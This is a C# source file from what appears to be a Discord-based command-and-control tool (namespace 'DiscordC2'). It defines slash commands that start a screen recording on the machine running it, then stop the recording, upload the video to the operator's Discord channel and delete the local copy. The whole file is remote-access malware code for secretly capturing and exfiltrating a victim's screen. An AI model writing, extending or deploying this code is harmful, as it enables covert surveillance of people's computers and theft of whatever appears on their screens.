using DSharpPlus.SlashCommands;
using System;
using System.IO;
using System.Threading.Tasks;

namespace DiscordC2
{
    public class SlashCommands : ApplicationCommandModule
    {
        [SlashCommand("sc", "Starts a screen recording.")]
        public async Task StartScreenRecording(InteractionContext ctx)
        {
            try
            {
                if (ScreenRecorder.IsRecording(ctx.Channel.Id))
                {
                    await ctx.CreateResponseAsync(DSharpPlus.InteractionResponseType.ChannelMessageWithSource, new DSharpPlus.Entities.DiscordInteractionResponseBuilder().WithContent("A screen recording is already in progress in this channel."));
                    return;
                }

                ScreenRecorder.Start(ctx.Channel.Id);
                await ctx.CreateResponseAsync(DSharpPlus.InteractionResponseType.ChannelMessageWithSource, new DSharpPlus.Entities.DiscordInteractionResponseBuilder().WithContent("Screen recording started."));
            }
            catch (Exception ex)
            {
                await ctx.CreateResponseAsync(DSharpPlus.InteractionResponseType.ChannelMessageWithSource, new DSharpPlus.Entities.DiscordInteractionResponseBuilder().WithContent($"An error occurred: {ex.Message}"));
            }
        }

        [SlashCommand("sc_stop", "Stops the screen recording and uploads the file.")]
        public async Task StopScreenRecording(InteractionContext ctx)
        {
            try
            {
                if (!ScreenRecorder.IsRecording(ctx.Channel.Id))
                {
                    await ctx.CreateResponseAsync(DSharpPlus.InteractionResponseType.ChannelMessageWithSource, new DSharpPlus.Entities.DiscordInteractionResponseBuilder().WithContent("No screen recording is in progress in this channel."));
                    return;
                }

                await ctx.DeferAsync();

                string filePath = ScreenRecorder.Stop(ctx.Channel.Id);
                using (var fs = new FileStream(filePath, FileMode.Open, FileAccess.Read))
                {
                    await ctx.FollowUpAsync(new DSharpPlus.Entities.DiscordFollowupMessageBuilder().WithContent("Screen recording stopped.").AddFile(fs));
                }
                File.Delete(filePath);
            }
            catch (Exception ex)
            {
                await ctx.FollowUpAsync(new DSharpPlus.Entities.DiscordFollowupMessageBuilder().WithContent($"An error occurred: {ex.Message}"));
            }
        }
    }
}
